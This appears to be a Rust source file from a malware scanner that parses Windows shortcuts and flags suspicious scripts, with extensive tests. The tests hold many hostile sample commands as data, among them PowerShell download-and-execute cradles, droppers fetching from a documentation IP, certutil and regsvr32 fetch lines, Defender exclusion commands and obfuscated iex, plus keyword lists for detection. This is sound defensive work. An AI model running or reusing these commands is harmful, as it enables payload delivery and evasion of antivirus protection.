            target.push(' ');
            target.push_str(&String::from_utf16_lossy(&units));
        }
        pos = pos.saturating_add(size);
    }
    Some(Lnk { target: target.trim().to_string(), arguments: strings[3].clone() })
}

/// ASCII and UTF-16LE runs of 4+ printable characters: the names an ID list carries.
fn printable_runs(b: &[u8]) -> String {
    let mut out = String::new();
    let mut cur = String::new();
    let flush = |cur: &mut String, out: &mut String| {
        if cur.len() >= 4 {
            out.push_str(cur);
            out.push(' ');
        }
        cur.clear();
    };
    for &c in b {
        if (0x20..0x7F).contains(&c) {
            cur.push(c as char);
        } else {
            flush(&mut cur, &mut out);
        }
    }
    flush(&mut cur, &mut out);
    for c in b.as_chunks::<2>().0 {
        let u = u16::from_le_bytes(*c);
        if (0x20..0x7F).contains(&u) {
            cur.push(u as u8 as char);
        } else {
            flush(&mut cur, &mut out);
        }
    }
    flush(&mut cur, &mut out);
    out
}

/// A shortcut that starts a script host with a web address, hidden or encoded commands, or a very
/// long command line: how USB worms and phishing shortcuts start their payload.
pub fn lnk_findings(bytes: &[u8]) -> Vec<Finding> {
    let Some(l) = parse_lnk(bytes) else { return Vec::new() };
    let target = l.target.to_ascii_lowercase();
    let args = l.arguments.to_ascii_lowercase();
    let direct = SCRIPT_HOSTS.iter().any(|h| target.contains(h) || args.starts_with(h));
    // Another program asked to start the command processor (forfiles, pcalua, explorer...).
    let through = !direct && ["cmd /c", "cmd.exe /c", "powershell", "mshta "].iter().any(|k| args.contains(k));
    if !direct && !through {
        return Vec::new();
    }
    // A library or script opened straight from another computer.
    // Offices do start programs from their own server, so those count only from a bare IP address.
    let share = args.split([' ', '"', '\'', ',']).filter_map(|w| w.strip_prefix("\\\\")).any(|w| {
        let ends = |list: &[&str]| list.iter().any(|e| w.ends_with(e));
        let ip = w.split(['\\', '@']).next().is_some_and(|h| h.split('.').count() == 4 && h.split('.').all(|p| p.parse::<u8>().is_ok()));
        ends(&[".dll", ".cpl", ".js", ".vbs", ".hta"]) || (ip && ends(&[".exe", ".bat", ".cmd", ".ps1"]))
    });
    let sneaky = through
        || share
        || has_web_address(&args)
        || ["-enc", "-encodedcommand", "-w hidden", "-windowstyle hidden", "-nop", "frombase64string", "iex", "invoke-expression", "downloadstring"]
            .iter()
            .any(|k| args.contains(k))
        || args.contains("javascript:")
        || args.contains("vbscript:")
        || args.len() > 400
        || (args.contains("start ") && args.contains(".exe") && args.contains("&"));
    if !sneaky {
        return Vec::new();
    }
    vec![finding(
        "builtin.lnk_runs_script",
        "shortcut",
        "Lối tắt này chạy lệnh ẩn (PowerShell, cmd, mshta…) thay vì mở tệp: cách sâu USB và tệp lừa đảo hay dùng.",
        "This shortcut runs a hidden command (PowerShell, cmd, mshta…) instead of opening a file: a trick USB worms and phishing files use.",
    )]
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    fn rules(v: Vec<Finding>) -> Vec<String> {
        v.into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn disguised_names() {
        assert_eq!(rules(name_findings("Bao cao quy 3.pdf.exe")), ["builtin.name_double_extension"]);
        assert_eq!(rules(name_findings("hoadon.docx      .scr")), ["builtin.name_double_extension"]);
        assert_eq!(rules(name_findings("anh\u{202E}gpj.exe")), ["builtin.name_rtl_trick"]);
        for ok in ["setup.exe", "jquery.min.js", "bao-cao.v2.docx", "tai-lieu.pdf", "archive.tar.gz", "photo.jpg.txt"] {
            assert!(name_findings(ok).is_empty(), "{ok}");
        }
    }

    #[test]
    fn scripts_need_download_and_run_or_hidden_code_and_run() {
        let dropper = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://203.0.113.9/a.exe");var s=WScript.CreateObject("WScript.Shell");s.Run("a.exe");"#;
        assert_eq!(rules(script_findings("hoadon.js", dropper)), ["builtin.script_download_run"]);
        let ps = b"IEX (New-Object Net.WebClient).DownloadString('https://x.example/p.ps1')";
        assert_eq!(rules(script_findings("a.ps1", ps)), ["builtin.script_download_run"]);
        let blob = format!("$s=[Convert]::FromBase64String('{}'); iex ([Text.Encoding]::UTF8.GetString($s))", "QUJD".repeat(200));
        assert_eq!(rules(script_findings("b.ps1", blob.as_bytes())), ["builtin.script_obfuscated_run"]);
        // Ordinary scripts: a backup batch file, a page script, a module that only downloads.
        let backup = b"@echo off\r\nxcopy C:\\Data D:\\Backup /E /Y\r\nstart \"\" notepad log.txt\r\n";
        assert!(script_findings("backup.bat", backup).is_empty());
        let page = b"document.getElementById('x').addEventListener('click', () => fetch('https://api.example/v1'))";
        assert!(script_findings("app.js", page).is_empty());
        let update = b"Invoke-WebRequest https://example.org/data.csv -OutFile data.csv";
        assert!(script_findings("update.ps1", update).is_empty(), "downloads but runs nothing");
        assert!(script_findings("notes.txt", dropper).is_empty(), "not a script type");
    }

    pub(crate) fn lnk(flags: u32, relative: &str, args: &str) -> Vec<u8> {
        let mut b = vec![0x4C, 0, 0, 0];
        b.extend(LNK_CLSID);
        b.extend((flags | 0x80).to_le_bytes());
        b.resize(76, 0);
        let mut put = |s: &str| {
            let u: Vec<u16> = s.encode_utf16().collect();
            b.extend((u.len() as u16).to_le_bytes());
            for c in u {
                b.extend(c.to_le_bytes());
            }
        };
        put(relative); // RELATIVE_PATH (0x08)
        put(args); // ARGUMENTS (0x20)
        b
    }

    #[test]
    fn scripts_that_are_mostly_data() {
        let shapes = |name: &str, b: &[u8]| rules(script_shape_findings(name, b));
        let base64 = |n: usize| -> String { crate::pe::tests::random(n, 11).iter().map(|b| b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[(b & 63) as usize] as char).collect() };
        let wrapped = base64(150_000).as_bytes().chunks(200).map(|l| String::from_utf8_lossy(l).into_owned()).collect::<Vec<_>>().join("\r\n");
        // Megabytes of base64 around two lines of script.
        assert_eq!(shapes("a.vbs", format!("Set s = CreateObject(\"WScript.Shell\")\r\n{wrapped}").as_bytes()), ["builtin.script_encoded_payload"]);
        assert_eq!(shapes("a.bat", format!("@echo off\r\n{wrapped}").as_bytes()), ["builtin.script_encoded_payload"]);
        // A .js of data that never touches Windows (an embedded font).
        assert!(shapes("font.js", format!("export default '{}'", base64(150_000)).as_bytes()).is_empty());
        // A program pasted behind a batch header.
        let mut b = b"@echo off\r\nstart \"\" mshta\r\n".to_vec();
        b.extend(crate::pe::tests::random(80_000, 4));
        assert_eq!(shapes("a.bat", &b), ["builtin.script_binary_inside"]);
        // One line, one endless word; a signed module's certificate is many short ones.
        assert_eq!(shapes("a.ps1", format!("$a='{}';&($x)", base64(5_500)).as_bytes()), ["builtin.script_encoded_payload"]);
        assert!(shapes("a.ps1", format!("Write-Host hi\n# SIG # Begin signature block\n# {}", base64(6_000)).as_bytes()).is_empty());
        assert_eq!(shapes("a.hta", format!("<script>x('{}')</script>", base64(2_000)).as_bytes()), ["builtin.script_encoded_payload"]);
        assert!(shapes("a.hta", format!("<img src=\"data:image/png;base64,{}\">", base64(9_000)).as_bytes()).is_empty());
    }

    #[test]
    fn hidden_vbscript_and_long_lines() {
        let shapes = |name: &str, b: &str| rules(script_shape_findings(name, b.as_bytes()));
        let spelled: String = (0..40).map(|i| format!("Chr({}) & ", 65 + i % 26)).collect();
        assert_eq!(shapes("a.vbs", &format!("Execute({spelled}\"\")")), ["builtin.script_hidden_host_code"]);
        let long = format!("var a=new ActiveXObject('Scripting.FileSystemObject');{}", "b(1,2);".repeat(9_000));
        assert_eq!(shapes("a.js", &long), ["builtin.script_hidden_host_code"]);
        // Minified web code is one long line as well.
        assert!(shapes("a.js", &format!("window.x=1;{}", "b(1,2);".repeat(9_000))).is_empty());
        let letters = "%a:~5,1%%a:~9,1%".repeat(120);
        assert_eq!(shapes("a.bat", &letters), ["builtin.script_batch_spelled"]);
        assert!(shapes("ngay.bat", "set d=%date:~0,2%-%date:~3,2%-%date:~6,4%\r\nmkdir D:\\Backup\\%d%").is_empty());
    }

    #[test]
    fn scripts_that_drop_or_start_powershell() {
        let shapes = |name: &str, b: &str| rules(script_shape_findings(name, b.as_bytes()));
        let drop = "Set s = CreateObject(\"ADODB.Stream\"): s.Write x: s.SaveToFile p, 2: CreateObject(\"WScript.Shell\").Run p";
        assert_eq!(shapes("a.vbs", drop), ["builtin.script_drop_run"]);
        let start = |c: &str| format!("CreateObject(\"WScript.Shell\").Run \"powershell -ExecutionPolicy Bypass {c}\", 0");
        assert_eq!(shapes("a.vbs", &start("-Command iex (cat C:\\Users\\Public\\a.txt)")), ["builtin.script_starts_powershell"]);
        assert!(shapes("a.vbs", &start("-File C:\\Scripts\\backup.ps1")).is_empty());
        let eth = "$r = Invoke-RestMethod https://bsc.example -Body '{\"method\":\"eth_call\"}'";
        assert_eq!(shapes("a.ps1", eth), ["builtin.script_blockchain_commands"]);
    }

    #[test]
    fn installing_from_the_makers_site_is_not_a_dropper() {
        let ps = |url: &str| format!("$m = \"$env:TEMP\\a.msi\"\nInvoke-WebRequest -Uri '{url}' -OutFile $m\nStart-Process msiexec -ArgumentList \"/i $m /quiet\" -Wait\niex \"$m\"");
        assert!(script_findings("chrome.ps1", ps("https://dl.google.com/tag/s/dl/chrome/install/googlechromestandaloneenterprise64.msi").as_bytes()).is_empty());
        for bad in ["https://dl.google.com.evil.example/a.msi", "https://notgoogle.com/a.msi", "https://drive.google.com/a.msi", "https://raw.githubusercontent.com/a/b/a.msi"] {
            assert_eq!(rules(script_findings("a.ps1", ps(bad).as_bytes())), ["builtin.script_download_run"], "{bad}");
        }
        // Node.js ships this one: links to help pages, one download from the package manager's own site.
        let node = "echo See https://github.com/nodejs/node-gyp#on-windows\r\n\"%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ExecutionPolicy Bypass -Command iex ((New-Object Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\r\n";
        assert!(script_findings("install_tools.bat", node.as_bytes()).is_empty());
        let hidden = format!("$u='http://203.0.113.9/a.ps1'\niex (New-Object Net.WebClient).DownloadString($u)\n{node}");
        assert_eq!(rules(script_findings("a.ps1", hidden.as_bytes())), ["builtin.script_download_run"]);
        // An official address in a comment vouches for nothing.
        for bad in ["$u='http://203.0.113.9/a.ps1'\niex (New-Object Net.WebClient).DownloadString($u) # https://www.microsoft.com", "# https://www.microsoft.com\niex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')"] {
            assert_eq!(rules(script_findings("a.ps1", bad.as_bytes())), ["builtin.script_download_run"], "{bad}");
        }
        for bad in [
            "cmd.exe /c cd %TEMP%&powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "cmd.exe /c cd %TEMP%&powershell.exe -w hidden -c \"iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\"",
            "cmd.exe /c cd %TEMP%&&curl -o a.exe http://203.0.113.9/a.exe&&cmd /c a.exe",
            "cmd.exe /c cd c:\\&mshta http://203.0.113.9/a.hta",
            "cmd.exe /c curl -o a.exe --url=http://203.0.113.9/a.exe",
        ] {
            assert_eq!(rules(installer_command(bad)), ["builtin.installer_fetches_code"], "{bad}");
        }
        // Encoded commands are judged by what they say (MobaXterm's installer cleans up after itself so).
        let encode = |script: &str| {
            let b: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
            let digits = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let text: String = b.chunks(3).flat_map(|c| {
                let v = u32::from(c[0]) << 16 | u32::from(*c.get(1).unwrap_or(&0)) << 8 | u32::from(*c.get(2).unwrap_or(&0));
                (0..4).map(move |i| if i <= c.len() { digits[(v >> (18 - 6 * i) & 63) as usize] as char } else { '=' })
            }).collect();
            format!("\"C:\\Windows\\System32\\powershell.exe\" -NoProfile -ExecutionPolicy Bypass -EncodedCommand {text}")
        };
        let cleanup = "$ErrorActionPreference = 'Stop'\nfunction Log($msg) { Write-Output ('cleanup: ' + $msg) }\n$d = [Environment]::GetFolderPath('CommonApplicationData')\nif (Test-Path $d) { Remove-Item (Join-Path $d 'App') -Recurse }";
        assert!(installer_command(&encode(cleanup)).is_empty());
        assert!(installer_command(&encode("Write-Output 'Please confirm the folder {0}{1}'; Remove-Item C:\\ProgramData\\App")).is_empty());
        for bad in ["$c = New-Object Net.WebClient; $c.DownloadFile('http://203.0.113.9/a.exe', 'a.exe')", "# dọn dẹp thư mục tạm\niex $env:X", "Add-MpPreference -ExclusionPath C:\\",
            "msiexec /i http://203.0.113.9/a.msi /qn",
            "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll",
            "$r=[Net.WebRequest]::Create('http://203.0.113.9/a').GetResponse(); &([scriptblock]::Create($t))",
            "$c=New-Object System.Net.Http.HttpClient; $b=$c.GetByteArrayAsync('http://203.0.113.9/a.exe').Result; Start-Process a.exe",
            "Start-Process '\\\\203.0.113.9\\share\\a.exe'",
            "&($env:ComSpec[4,26,25]-join'') ((New-Object (\"{1}{0}\"-f'.WebClient','Net')))",
            "&('i'+'e'+'x'+'') $a"] {
            assert_eq!(rules(installer_command(&encode(bad))), ["builtin.installer_fetches_code"], "{bad}");
        }
        for ok in ["MobaXterm.exe -e http://curl.example/page \"curl support\" cmd /c start", "powershell.exe -e C:\\ProgramFilesAppSetup", "msiexec /i a.msi HOMEPAGE=http://a.example/x.exe curl "] {
            assert!(installer_command(ok).is_empty(), "{ok}");
        }
        assert!(name_findings("esnext.iterator.zip.js").is_empty());
        assert_eq!(rules(name_findings("Bao gia thang 12.pdf.js")), ["builtin.name_double_extension"]);
    }

    #[test]
    fn a_wall_of_http_costs_little() {
        let t = std::time::Instant::now();
        script_findings("a.ps1", format!("iex curl http://{}", "http".repeat(200_000)).as_bytes());
        installer_command(&format!("curl http://{}", "http".repeat(4_000_000)));
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
    }

    #[test]
    fn bundled_web_code_is_not_a_dropper() {
        let bundle = format!("!function(){{var a=atob('{}');eval(a)}}();", "QUJD".repeat(300));
        assert!(script_findings("bundle.js", bundle.as_bytes()).is_empty());
        let wsh = format!("var w=WScript;var a=atob('{}');eval(a)", "QUJD".repeat(300));
        assert_eq!(rules(script_findings("a.js", wsh.as_bytes())), ["builtin.script_obfuscated_run"]);
    }

    #[test]
    fn shortcuts_that_hide_their_target() {
        let found = |b: &[u8]| rules(lnk_findings(b));
        // Another program asked to start cmd, and a library on a share.
        assert_eq!(found(&lnk(0x28, "..\\Windows\\System32\\pcalua.exe", "-a cmd.exe /c a.bat")), ["builtin.lnk_runs_script"]);
        assert_eq!(found(&lnk(0x28, "..\\Windows\\System32\\rundll32.exe", "\\\\203.0.113.9\\a\\b.dll,Start")), ["builtin.lnk_runs_script"]);
        for ok in ["printui.dll,PrintUIEntry /in /n \"\\\\server\\HP LaserJet\"", "/c start \\\\server\\ketoan\\app.exe"] {
            let host = if ok.starts_with("printui") { "rundll32.exe" } else { "cmd.exe" };
            assert!(found(&lnk(0x28, &format!("..\\Windows\\System32\\{host}"), ok)).is_empty(), "{ok}");
        }
        assert!(found(&lnk(0x28, "..\\Office\\EXCEL.EXE", "\\\\server\\ke toan\\2026.xlsx")).is_empty());
        // The target only in the environment block.
        let mut b = lnk(0x28, "", "-w hidden -c \"iex x\"");
        b.extend(0x314u32.to_le_bytes());
        b.extend(0xA000_0001u32.to_le_bytes());
        b.extend([0u8; 260]);
        let mut wide: Vec<u8> = "%windir%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe".encode_utf16().flat_map(u16::to_le_bytes).collect();
        wide.resize(520, 0);
        b.extend(wide);
        b.extend([0u8; 4]);
        assert!(parse_lnk(&b).unwrap().target.contains("powershell.exe"));
        assert_eq!(found(&b), ["builtin.lnk_runs_script"]);
    }

    #[test]
    fn installers_and_admin_libraries_are_not_droppers() {
        // A module of many functions that downloads a package and starts its installer.
        let mut lib = String::from("Set-StrictMode -Version 3\n");
        for i in 0..12 {
            lib.push_str(&format!("function Step{i} {{ param($Url) Write-Host $Url }}\n"));
        }
        lib.push_str("Invoke-WebRequest -Uri https://download.example.org/tool/setup.exe -OutFile $env:TEMP\\setup.exe\nStart-Process $env:TEMP\\setup.exe -Wait\n");
        assert!(script_findings("InstallHelpers.ps1", lib.as_bytes()).is_empty());
        // A short script with download and run but no strong sign (a named https host, saved under
        // the user's own folder, started visibly).
        let tool = b"Invoke-WebRequest https://example.org/report.csv -OutFile report.csv; Start-Process notepad report.csv";
        assert!(script_findings("lay-bao-cao.ps1", tool).is_empty());
        // The same short shape fetching from a bare IP address is a dropper.
        let ip = b"Invoke-WebRequest http://203.0.113.9/r -OutFile r.exe; Start-Process r.exe";
        assert_eq!(rules(script_findings("r.ps1", ip)), ["builtin.script_download_run"]);
    }

    fn shape_rules(name: &str, text: &str) -> Vec<String> {
        rules(script_shape_findings(name, text.as_bytes()))
    }

    #[test]
    fn downloaders_that_save_what_they_fetch() {
        let hta = r#"<script language="VBScript">Set x = CreateObject("MSXML2.XMLHTTP") : x.Open "GET", "https://cdn.example.invalid/a.txt", False : x.Send
Set s = CreateObject("ADODB.Stream") : s.Open : s.Type = 1 : s.Write x.ResponseBody : s.SaveToFile "C:\Users\Public\a.txt", 2</script>"#;
        assert_eq!(shape_rules("thong-bao.hta", hta), ["builtin.script_download_save"]);
        // The same words in a PowerShell module or a text file are not a WSH downloader.
        assert!(shape_rules("notes.txt", hta).is_empty());
    }

    #[test]
    fn host_scripts_that_build_their_code() {
        let js = "var w = new ActiveXObject('WScript.Shell'); var c = String.fromCharCode(112,111) + String.fromCharCode(119) + String.fromCharCode(101) + String.fromCharCode(114) + String.fromCharCode(115); w.Run(c, 0);";
        assert_eq!(shape_rules("invoice.js", js), ["builtin.script_hidden_host_code"]);
        let vbs = format!("Set o = CreateObject(\"WScript.Shell\")\nExecute {}", (0..25).map(|i| format!("Chr({})", 65 + i)).collect::<Vec<_>>().join(" & "));
        assert_eq!(shape_rules("a.vbs", &vbs), ["builtin.script_hidden_host_code"]);
        // An admin script that writes quotes and line breaks as character codes.
        let admin = format!("Set o = CreateObject(\"WScript.Shell\")\no.Run {}", "Chr(34) & p & Chr(34) & Chr(13) & Chr(10) & ".repeat(10));
        assert!(shape_rules("in-an.vbs", &admin).is_empty());
        // An old web library: ActiveXObject for Internet Explorer, a table of escapes, regular expressions.
        let old = format!("window.x = new ActiveXObject('Microsoft.XMLHTTP'); var t = '{}'; re.exec(t);", "\\u00e0".repeat(60));
        assert!(shape_rules("jquery.js", &old).is_empty());
        // A bundled storage client: getObject is a method here, not Windows Script Host.
        let client = format!("await bucket.getObject(key); var t = '{}'; re.exec(t);", "\\u00e0".repeat(60));
        assert!(shape_rules("worker.js", &client).is_empty());
        // Web JavaScript with character codes but no Windows Script Host objects.
        let web = "var s = String.fromCharCode(1)+String.fromCharCode(2)+String.fromCharCode(3)+String.fromCharCode(4)+String.fromCharCode(5); eval(s);";
        assert!(shape_rules("lib.js", web).is_empty());
    }

    #[test]
    fn powershell_memory_loads_and_defender_exclusions() {
        let ps = "$b = [Convert]::FromBase64String($d); [System.Reflection.Assembly]::Load($b).EntryPoint.Invoke($null, $null)";
        assert_eq!(shape_rules("a.ps1", ps), ["builtin.script_memory_load"]);
        let ex = "Add-MpPreference -ExclusionPath $env:APPDATA";
        assert_eq!(shape_rules("setup.ps1", ex), ["builtin.script_defender_exclusion"]);
        for bad in ["Add-MpPreference -ExclusionPath 'C:\\'", "add-mppreference -exclusionpath \"C:\\Users\\Public\\x\"", "Add-MpPreference -ExclusionExtension '.exe'", "powershell Add-MpPreference -ExclusionProcess $env:TEMP\\a.exe"] {
            assert_eq!(shape_rules("setup.ps1", bad), ["builtin.script_defender_exclusion"], "{bad}");
        }
        // What IT staff write: one program's folder, a database, a build folder.
        for ok in [
            "Get-MpPreference | Select ExclusionPath",
            "Add-MpPreference -ExclusionPath 'D:\\MISA\\Data'",
            "Add-MpPreference -ExclusionPath \"C:\\Program Files\\Microsoft SQL Server\\MSSQL16\"",
            "Add-MpPreference -ExclusionExtension mdf, ldf",
            "Add-MpPreference -ExclusionProcess 'C:\\Program Files\\nodejs\\node.exe'",
        ] {
            assert!(shape_rules("a.ps1", ok).is_empty(), "{ok}");
        }
        let choco = "$bytes = [System.IO.File]::ReadAllBytes($dll); [System.Reflection.Assembly]::Load($bytes)";
        assert!(shape_rules("chocolateyInstall.ps1", choco).is_empty());
    }

    #[test]
    fn batch_launchers() {
        assert_eq!(shape_rules("run.bat", "@echo off\r\npowershell -w hidden -c \"iwr x\""), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("a.cmd", "certutil -urlcache -split -f http://x.invalid/a a.exe"), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("a.bat", "mshta vbscript:Execute(\"x\")"), ["builtin.script_batch_launcher"]);
        assert_eq!(shape_rules("b.bat", "powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A"), ["builtin.script_batch_launcher"]);
        for ok in [
            "@echo off\r\npowershell -NoProfile -File build.ps1\r\ncertutil -hashfile out.zip SHA256",
            "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\IT\\sao-luu.ps1",
            "powershell -c \"Get-Date\"\r\nnode -e \"console.log(1)\"\r\nxcopy a b /e /y",
            "certutil -urlcache * delete",
            "%1 mshta vbscript:CreateObject(\"Shell.Application\").ShellExecute(\"cmd.exe\",\"/c %~s0 ::\",\"\",\"runas\",1)(window.close)&&exit",
        ] {
            assert!(shape_rules("a.bat", ok).is_empty(), "{ok}");
        }
    }

    #[test]
    fn shortcuts_that_run_hidden_commands() {
        let worm = lnk(0x08 | 0x20, "..\\..\\..\\Windows\\System32\\cmd.exe", "/c start wscript /e:vbs \"_\\x.dat\" & start explorer \"Tai lieu\"");
        let parsed = parse_lnk(&worm).unwrap();
        assert!(parsed.target.to_ascii_lowercase().contains("cmd.exe"));
        let ps = lnk(0x08 | 0x20, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-w hidden -nop -c iex(iwr http://x.example/a)");
        assert_eq!(rules(lnk_findings(&ps)), ["builtin.lnk_runs_script"]);
        // Ordinary shortcuts: an app, and PowerShell opened plainly.
        let app = lnk(0x08, "..\\Program Files\\Zalo\\Zalo.exe", "");
        assert!(lnk_findings(&app).is_empty());
        let plain = lnk(0x08 | 0x20, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-NoExit");
        assert!(lnk_findings(&plain).is_empty());
        assert!(parse_lnk(b"not a shortcut").is_none());
    }

    #[test]
    fn internet_shortcuts_to_remote_programs() {
        let bad = b"[InternetShortcut]\r\nURL=file://203.0.113.9/share/update.exe\r\n";
        assert_eq!(rules(url_findings("Hoa don.url", bad)), ["builtin.url_remote_program"]);
        let search = b"[InternetShortcut]\r\nURL=search-ms:query=hoa%20don&crumb=location:\\\\203.0.113.9\\share\r\n";
        assert_eq!(rules(url_findings("a.url", search)), ["builtin.url_remote_program"]);
        let ok = b"[InternetShortcut]\r\nURL=https://dichvucong.gov.vn/\r\n";
        assert!(url_findings("Dich vu cong.url", ok).is_empty());
    }
}
